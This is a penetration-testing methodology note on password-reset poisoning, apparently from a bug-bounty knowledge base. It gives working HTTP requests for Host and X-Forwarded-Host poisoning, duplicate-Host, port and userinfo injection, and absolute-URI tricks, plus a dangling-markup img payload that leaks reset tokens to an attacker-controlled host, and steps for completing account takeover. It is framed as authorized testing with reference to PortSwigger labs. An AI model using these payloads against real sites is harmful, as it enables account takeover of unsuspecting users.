# Password-Reset Poisoning

The flagship app-logic Host attack: make the target generate a reset (or verify/invite/
magic-login) link that points at **your** host, so the victim's single-use **token**
reaches you → account takeover. This file is the detailed how-to behind catalog §B.
Foundation: PortSwigger [Password reset poisoning](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning)
and the [reset-poisoning-via-middleware lab](https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-poisoning-via-middleware).

> Cross-ref `../auth/04-password-reset-flaws.md` for the non-Host reset weaknesses
> (token entropy, reuse, host-less leaks, race). Host poisoning is one *delivery* vector
> into that flow — chain the two.

---

## 1. The mechanism

A typical reset endpoint does, server-side:
```
token = generate_token(user)
link  = "https://" + request.host + "/reset?token=" + token      # <-- request.host is attacker-influenced
send_email(user.email, link)
```
If `request.host` comes from the (attacker-controlled) `Host` or `X-Forwarded-Host`
header, the emailed link's authority is yours. Two ways the token then reaches you:

- **Click-based:** victim clicks `https://‹YOUR-HOST›/reset?token=…` → the token is in the
  request to your server (and in the `Referer` if they get bounced onward).
- **Render-based (no click):** the mail client auto-loads a resource; with dangling
  markup the token is dragged into a URL your server receives (§5).

Then: use the token on the *real* site to set a new password → **ATO**.

## 2. Find the flow & baseline it

1. Identify every endpoint that emails a link: `forgot-password`, `reset`, `recover`,
   `password/email` (Laravel), `wp-login.php?action=lostpassword` (WordPress),
   email-verify, invite, magic-login, "confirm device", MFA-enrollment.
2. Trigger a reset for **your own** test account with the *normal* Host and read the
   received email. Note: link host, scheme, path, token format, and whether the mail is
   HTML (dangling-markup-capable) or plain text.
3. Now poison and re-trigger. Compare the link host.

## 3. Classic Host poisoning (catalog B1)

```http
POST /forgot-password HTTP/1.1
Host: ‹YOUR-HOST›
Content-Type: application/x-www-form-urlencoded

username=‹YOUR-TEST-ACCOUNT›
```
If the received link is `https://‹YOUR-HOST›/reset?token=…`, the app trusts raw `Host`.
Confirm against your own account first; only then target your other authorized test
account to prove victim ATO.

## 4. `X-Forwarded-Host` / middleware variant (catalog B2) ★

When the front-end validates `Host` (you get an error or the real host in the link),
keep a valid `Host` and add the override the app/middleware trusts:
```http
POST /forgot-password HTTP/1.1
Host: ‹TARGET›
X-Forwarded-Host: ‹YOUR-HOST›

username=‹YOUR-TEST-ACCOUNT›
```
⚑ Common pitfall (PortSwigger forum): supply a **bare host**, not a full URL — match the
format of the existing `Host` (no scheme, no path). `X-Forwarded-Host: ‹YOUR-HOST›`, not
`https://‹YOUR-HOST›/`.

If `X-Forwarded-Host` is stripped, climb the matrix (`06`): `Forwarded: host=‹YOUR-HOST›`,
`X-Host`, `X-Forwarded-Server`, `X-HTTP-Host-Override`, `X-Original-Host`. Use Burp
**Param Miner → Guess headers** to discover which one the stack honors.

## 5. Dangling-markup variant (victim never clicks) ★

When the victim won't click your domain but the mail is HTML and renders, inject an
**unterminated** attribute so everything after your host — including the token — becomes
part of a URL the mail client fetches from you.

Send:
```http
POST /forgot-password HTTP/1.1
Host: ‹TARGET›
X-Forwarded-Host: ‹YOUR-HOST›/'><img src='//‹YOUR-HOST›/log?

username=victim
```
The email's `href` (built as `https://<host>/reset?token=…`) becomes:
```html
<a href='https://‹YOUR-HOST›/'><img src='//‹YOUR-HOST›/log?/reset?token=‹TOKEN›'>...
```
When the client loads the image, your server logs `…/log?/reset?token=‹TOKEN›`. Adjust
quote style (`'` vs `"`) to match the email template's attribute quoting.
⚑ Needs: HTML email + the host reflected *before* the token in the same attribute +
remote-image loading not blocked. See the InfoSec Writeups walkthrough of the dangling-
markup reset lab for the exact template-quote matching.

## 6. Dual-Host split (catalog B4)

Validation inspects the first `Host`, the link builder the second (or the front-end
forwards both and the app reads the last):
```http
POST /forgot-password HTTP/1.1
Host: ‹TARGET›
Host: ‹YOUR-HOST›

username=victim
```
Try both orderings; also try indented/line-folded second Host (`06` A10) when a plain
duplicate is rejected.

## 7. Port-injection variant (catalog B5)

The allow-list validates the hostname but the link concatenates `host:port` and your
value lands in the port slot:
```http
Host: ‹TARGET›:‹YOUR-HOST›
```
→ link `https://‹TARGET›:‹YOUR-HOST›/reset?token=…`. Some clients parse everything after
`:` oddly; more reliable is the `@` userinfo trick so the real host becomes userinfo and
yours becomes the authority:
```http
Host: ‹TARGET›:80@‹YOUR-HOST›      →  https://‹TARGET›:80@‹YOUR-HOST›/reset?token=…
```
⚑ Browsers/mail clients treat `user:pass@host` → authority is `‹YOUR-HOST›`. Great when
the hostname before `@` must stay `‹TARGET›` to pass validation.

## 8. Absolute-URI request-line variant (catalog B6)

Some servers (and WSGI/CGI stacks) prefer the request target over `Host` when building
the external URL:
```http
POST https://‹YOUR-HOST›/forgot-password HTTP/1.1
Host: ‹TARGET›

username=victim
```
The front-end still routes by `Host: ‹TARGET›`, but the app's `build_absolute_uri()`
uses `‹YOUR-HOST›`.

## 9. Open-redirect-assisted (catalog B7)

Host is strictly allow-listed, but the link path is influenceable or passes through an
on-site open redirect. Make the final hop land on you while the host stays `‹TARGET›`:
```
https://‹TARGET›/account/reset?token=…&next=//‹YOUR-HOST›
https://‹TARGET›/redirect?url=https://‹YOUR-HOST›/?token=…
```
See `../open-redirect` for redirect primitives; the token leaks via `Referer` or the
`next`/`url` param.

## 10. Verify you actually have ATO (don't stop at the link)

1. Capture the token at your host.
2. On the **real** site, submit `GET/POST /reset?token=‹TOKEN›` and set a new password.
3. Log in with the new credentials → takeover confirmed.
4. ⚑ If the token is bound to the request host/IP, or the reset form re-checks Host, the
   captured token may not work on the real site — note that and fall back to click-based
   (victim lands on your host which you proxy to the real reset form) or the open-redirect
   chain.

## 11. Edge cases & tips

- **WordPress**: historically builds the reset URL from `SERVER_NAME`/host; test
  `wp-login.php?action=lostpassword` with poisoned Host/`X-Forwarded-Host`.
- **Plain-text email** kills dangling markup → use click-based or port/absolute-URI.
- **Token in the email body (not a link)** → poisoning the host doesn't help; that's an
  `../auth` token-leak issue instead.
- **Cache it for scale**: if the reset *response page* (not the email) reflects the host
  and is cacheable, that's a separate cache-poisoning finding (`07`, `../web-cache`).
- **Rate limits / account lockout**: respect program limits; one proof per authorized
  test account.

---

**Impact & reporting:** `07-exploitation-and-impact.md`. **Other delivery vectors:** `06`.
